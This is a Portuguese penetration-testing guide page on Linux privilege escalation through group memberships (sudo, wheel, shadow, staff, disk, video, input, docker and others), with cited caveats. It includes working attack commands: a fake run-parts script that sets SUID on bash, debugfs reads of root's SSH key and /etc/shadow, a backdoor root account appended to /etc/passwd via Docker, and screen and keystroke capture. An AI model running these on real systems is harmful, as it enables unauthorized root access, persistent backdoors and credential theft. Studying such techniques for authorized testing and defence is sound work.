# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Grupos interessantes - Escalonamento de privilégios no Linux

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Grupos Sudo/Admin

### <span class="translation-source-anchor" id="pe---method-1"></span>**EP - Método 1**

**Às vezes**, a política de **/etc/sudoers** do sistema (ou um arquivo incluído por ela) contém entradas como:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Isso significa que qualquer usuário correspondente a uma das entradas pode executar qualquer comando como qualquer usuário de destino por meio de `sudo` (sujeito ao restante da política).<sup>[[3]](#references)</sup>

Se esse for o caso, para **se tornar root, basta executar**:

```
sudo su
```

Se `sudo -l` permitir uma chamada restrita a `adduser` que aceite apenas um nome de usuário, verifique se ela cria um grupo primário com o mesmo nome, caso ele ainda não exista. Uma nova conta nesse grupo pode obter privilégios se a política efetiva do sudoers já os conceder a `%group`; verifique tanto o comportamento de criação do grupo quanto a regra do grupo antes de considerar isso um caminho de escalonamento. Criar uma conta altera o sistema, portanto, inspecione a política primeiro.

### <span class="translation-source-anchor" id="pe---method-2"></span>EP - Método 2

Encontre todos os binários SUID e verifique se há o binário **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Se **pkexec for um binário SUID**, ele só poderá executar um programa como outro usuário quando o polkit autorizar a ação solicitada; o bit SUID, por si só, não garante acesso root. Verifique a política instalada e a autorização da sessão de destino, em vez de presumir que pertencer ao grupo **sudo** ou **admin** é suficiente.<sup>[[4]](#references)[[5]](#references)</sup>

Para o caminho distinto de [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), primeiro verifique se `pkexec` é um arquivo executável **pertencente ao root e com SUID** . Um binário instalado sem esse bit não corresponde ao escalonamento local de privilégios via SUID descrito no aviso. Uma string de versão upstream é apenas uma pista: as distribuições podem [incorporar a correção em versões mais antigas do pacote](https://ubuntu.com/security/CVE-2021-4034), portanto, verifique o pacote do fornecedor instalado e as mitigações antes de considerá-lo vulnerável.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) é um caminho distinto no polkit: uma condição de corrida na autorização do D-Bus, não uma falha SUID do `pkexec`. Verifique o pacote polkit do fornecedor instalado e se uma ação privilegiada acessível pelo D-Bus pode realizar uma alteração útil; um caminho de criação de contas também exige um serviço adequado, como o AccountsService, e o acesso sudo de qualquer grupo novo depende da política sudo efetiva. Uma versão informada do polkit ou um serviço instalado, por si só, é apenas um candidato, especialmente quando os fornecedores [incorporam correções](https://access.redhat.com/security/cve/cve-2021-3560). A enumeração passiva não deve acionar a condição de corrida.

Nas distribuições que ainda usam o backend Local Authority mais antigo, inspecione as regras de grupo com:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Os nomes dos grupos relevantes e os padrões variam conforme a distribuição; um grupo só é útil aqui se a política local o especificar.<sup>[[5]](#references)</sup>

Para **se tornar root, você pode executar**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Se você tentar executar **pkexec** e receber este **erro**:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

Em uma sessão SSH sem um agente de autenticação registrado, `pkexec` pode falhar com esse erro mesmo quando a política permitiria a ação; o polkit documenta `pkttyagent` como um agente de autenticação em texto para sessões que não sejam de desktop. O comportamento exato depende da versão e da distribuição, portanto verifique a política local e a configuração do agente. Uma solução alternativa relatada para versões afetadas do NixOS usa **2 sessões SSH diferentes**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

Uma ACL que nega a uma conta acesso a `su` rege esse executável, não todas as formas de realizar uma ação autorizada por um administrador. Se uma credencial de administrador for exposta de forma independente, verifique se uma ação separada, como iniciar um serviço temporário do sistema por meio de `systemd-run`, é permitida pela política polkit efetiva, qual identidade o agente de autenticação aceita e qual identidade o serviço resultante usaria. [O Polkit distingue a autenticação como proprietário da sessão da autenticação como administrador](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), enquanto [systemd-run pode solicitar um serviço temporário ao gerenciador do sistema](https://systemd.io/CONTROL_GROUP_INTERFACE/). Uma entrada no histórico, um comando instalado ou um arquivo de política legível, por si só, não comprovam autorização nem a validade das credenciais; uma análise passiva não deve enviar credenciais nem iniciar uma unidade.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Grupo wheel

Às vezes, uma política sudoers também pode conter esta entrada:

```
%wheel	ALL=(ALL:ALL) ALL
```

Isso significa que qualquer usuário abrangido pela entrada pode executar qualquer comando como qualquer usuário de destino por meio de `sudo` (sujeito ao restante da política).<sup>[[3]](#references)</sup>

Se esse for o caso, para **se tornar root, basta executar**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Grupo shadow

Em sistemas cujas permissões permitem isso, os usuários do grupo **shadow** podem **ler** **/etc/shadow**; verifique as permissões efetivas e as ACLs no alvo:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Portanto, leia o arquivo e tente **quebrar alguns hashes**.

Uma observação rápida sobre o estado de bloqueio ao analisar hashes:
- Entradas com `!` ou `*` geralmente não permitem login interativo com senha.
- `!hash` significa que a senha foi bloqueada; os caracteres restantes representam o campo da senha antes do bloqueio.
- Um campo contendo `*` não é um hash `crypt(3)` válido e impede o login com senha UNIX; não deduza daí se uma senha foi definida anteriormente.
Isso é útil para classificar contas mesmo quando o login direto está bloqueado.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Grupo staff

**staff**: Permite que os usuários adicionem modificações locais ao sistema (`/usr/local`) sem precisar de privilégios de root (observe que os executáveis em `/usr/local/bin` estão na variável PATH de qualquer usuário e podem "substituir" os executáveis de mesmo nome em `/bin` e `/usr/bin`). Compare com o grupo "adm", mais relacionado a monitoramento e segurança.<sup>[[2]](#references)[[7]](#references)</sup>

Nas configurações do Debian em que `/usr/local/bin` precede `/usr/bin` em `PATH` (como nos exemplos abaixo), um comando sem caminho explícito encontra primeiro a cópia em `/usr/local/bin`; confirme o `PATH` efetivo no alvo.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Se um processo privilegiado localizar um comando sem caminho explícito por meio de um `/usr/local/bin` gravável, substituir esse comando pode fazer com que ele seja executado com os privilégios do processo; confirme o caminho efetivo e o acionador antes de testar.

Em sistemas Ubuntu, `pam_motd` executa scripts executáveis por meio de `run-parts --lsbsysinit` como root durante o login; tarefas do cron também podem usar `run-parts`, mas isso depende da distribuição e da configuração.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Em um novo acesso SSH, `pspy` pode ajudar a confirmar se esse caminho é realmente acionado no alvo; ele pode observar as linhas de comando dos processos sem acesso root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Explore**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Grupo disk

A associação ao grupo **disk** pode conceder acesso bruto a dispositivos de bloco e costuma estar **próxima do acesso root**; o Debian a descreve como praticamente equivalente ao root, mas verifique as permissões reais dos dispositivos e a configuração do armazenamento no alvo.<sup>[[7]](#references)</sup>

Os caminhos comuns de dispositivos incluem `/dev/sd*`, mas NVMe e outras configurações de armazenamento usam nomes diferentes.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` opera em sistemas de arquivos ext2/ext3/ext4; caminhos como `/root` e `/etc/shadow` acima são arquivos dentro do sistema de arquivos aberto, enquanto o segundo argumento de `dump` é um caminho de saída no sistema de arquivos nativo.<sup>[[8]](#references)</sup> Por exemplo, isso extrai `/tmp/asd1.txt` do sistema de arquivos aberto para `/tmp/asd2.txt` no sistema de arquivos nativo:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

A opção `-w` abre o sistema de arquivos com permissão de leitura e gravação, e o comando `write` copia um arquivo nativo para o sistema de arquivos aberto. Evite usá-lo em um sistema de arquivos ativo montado, pois as edições diretas podem corromper o sistema de arquivos; quando possível, trabalhe com uma imagem offline.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Grupo video

Com o comando `w`, você pode descobrir **quem está conectado ao sistema** , e ele mostrará uma saída semelhante à seguinte.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

A entrada **tty1** identifica o primeiro console virtual do Linux; por si só, ela não comprova que há um usuário fisicamente presente na máquina, especialmente em contêineres ou outros ambientes.<sup>[[21]](#references)</sup>

Em sistemas que expõem um dispositivo framebuffer legível, a associação ao grupo **video** pode conceder acesso a esse dispositivo. A interface framebuffer do Linux documenta `/dev/fb0` como um dispositivo de memória legível que pode ser copiado para obter uma captura da tela; o caminho `/sys/class/graphics/fb0/virtual_size` só está disponível quando esse atributo sysfs do fbdev está presente, portanto, verifique primeiro o alvo.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Se a versão instalada do **GIMP** oferecer um importador de dados brutos, abra **`screen.raw`** com esse importador; o suporte e os controles variam conforme a versão e o plug-in.<sup>[[22]](#references)</sup>

![Grupo disk - Grupo video: Para abrir a imagem bruta, você pode usar o GIMP; selecione o arquivo screen.raw e escolha Dados de imagem bruta como tipo de arquivo](<../../../images/image (463).png>)

Defina a largura e a altura da imagem de acordo com as dimensões do framebuffer; experimente os formatos de pixel/tipos de imagem disponíveis até que o resultado fique legível.<sup>[[9]](#references)</sup>

![Grupo disk - Grupo video: Em seguida, ajuste a largura e a altura para os valores usados na tela e experimente diferentes tipos de imagem (e selecione o que mostrar melhor a tela)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Grupo input

Em sistemas que concedem ao grupo `input` acesso de leitura aos dispositivos de eventos do teclado, um membro pode observar as teclas digitadas diretamente desse dispositivo. Verifique primeiro o modo e a ACL reais: uma sessão local ativa pode receber acesso por meio de uma ACL `uaccess`, e o nome do grupo, por si só, não garante acesso.<sup>[[23]](#references)[[24]](#references)</sup>

Encontre o manipulador `eventX` do teclado, confirme que a conta atual pode ler seu nó e monitore um breve teste autorizado com `evtest`. **Não** use `--grab`: essa opção obtém acesso exclusivo e pode impedir que outros aplicativos recebam a entrada.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` informa códigos de tecla, não texto pronto: o valor `1` significa pressionamento, `0` significa liberação e `2` significa repetição. Isso pode revelar teclas digitadas em outra sessão usando esse teclado físico, inclusive credenciais, mas não concede, por si só, acesso root. Um compositor de desktop não revoga o acesso ao nó de dispositivo bruto.<sup>[[25]](#references)</sup>

Para verificações mais abrangentes de identidade e sessão, consulte [usuários e sessões](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Grupo root

A participação no grupo **root** não concede o UID de root, mas arquivos graváveis pelo grupo e pertencentes a `root` ainda podem ser relevantes quando serviços ou bibliotecas privilegiados os utilizam. Verifique as permissões reais do arquivo e como ele é usado antes de considerá-lo uma via para escalonamento de privilégios.

**Verifique quais arquivos os membros de root podem modificar**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Grupo Docker

A participação no grupo `docker` concede acesso de nível root ao daemon do Docker em instalações padrão com root. Como as montagens bind são de leitura e gravação por padrão, um usuário que pode controlar esse daemon pode montar o `/` do host em um contêiner e alterar arquivos do host; isso efetivamente concede acesso root ao host.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

A participação em grupos pode estar dessincronizada entre `/etc/group`, `/etc/gshadow` e o token do processo atual. Se um usuário não constar em `id -nG`, mas `newgrp docker` funcionar, verifique o grupo exibido por `id` no novo shell e teste se o socket do Docker realmente permite gravação e atende a um daemon com root. O nome do grupo, por si só, não comprova o controle do host. Limite qualquer sondagem automatizada de `newgrp` para que uma solicitação de senha não interrompa a enumeração.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Por fim, se você não gostar de nenhuma das sugestões anteriores, ou se elas não estiverem funcionando por algum motivo (firewall da API do Docker?), você sempre pode tentar **executar um contêiner privilegiado e escapar dele** , conforme explicado aqui:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Se você tiver permissões de gravação no socket do Docker, leia [**esta publicação sobre como escalar privilégios explorando o socket do Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Grupo lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Grupo adm

Normalmente, **membros** do grupo **`adm`** têm permissão para **ler arquivos de log** localizados em _/var/log/_.\
Portanto, se você comprometeu um usuário desse grupo, definitivamente deve **dar uma olhada nos logs**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Grupos backup / operator / lp / mail

Esses grupos têm significados específicos conforme o serviço e a distribuição. O Debian documenta `backup` para backup/restauração delegados, `lp` para daemons de impressora e `mail` para `/var/mail`; portanto, verifique as permissões locais antes de considerar a participação nesses grupos uma via para escalonamento de privilégios.<sup>[[7]](#references)</sup>

Eles costumam ser vetores de **descoberta de credenciais** , em vez de vetores diretos para obter root:
- **backup**: pode expor arquivos compactados com configurações, chaves, despejos de bancos de dados ou tokens.
- **operator**: acesso operacional específico da plataforma que pode vazar dados confidenciais de execução.
- **lp**: filas/spools de impressão podem conter o conteúdo de documentos.
- **mail**: spools de e-mail podem expor links de redefinição, códigos OTP e credenciais internas.

Considere a associação a este grupo uma exposição de dados de alto impacto e investigue a reutilização de senhas/tokens.

## <span class="translation-source-anchor" id="auth-group"></span>Grupo auth

No OpenBSD, quando o S/Key está configurado, `/etc/skey` pertence a `root:auth` e o acesso aos registros exige o grupo `auth`; Os registros do YubiKey são armazenados em `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Uma configuração vulnerável do OpenBSD 6.6 com S/Key ou YubiKey ativado permitia que usuários locais com privilégios de `auth` se tornassem root; A Qualys documenta o pré-requisito e a cadeia de exploração, e o PoC vinculado a implementa.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Autenticação do pkexec/pkttyagent sem uma sessão gráfica (problema #18012 do NixOS)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [Grupos do sistema — Wiki do Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — páginas de manual do Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — Manual de referência do polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — Manual de referência do polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — página de manual do Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Manual de segurança do Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — página de manual do Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [O dispositivo de framebuffer — documentação do kernel Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — páginas de manual do Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — páginas de manual do Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — monitoramento de processos Linux sem privilégios](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Gerenciar o Docker como usuário não root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Executar contêineres — Documentação do Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — páginas de manual do OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — páginas de manual do OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Vulnerabilidades de autenticação no OpenBSD — Aviso de segurança da Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC de exploração local](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — página de manual do Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Dispositivos alocados pelo Linux (versão 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Importação e exportação de imagens — documentação do GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Orientações sobre permissões do dispositivo beep — Debian Sources](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — manual do systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Códigos de eventos de entrada — documentação do kernel Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — páginas de manual do Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
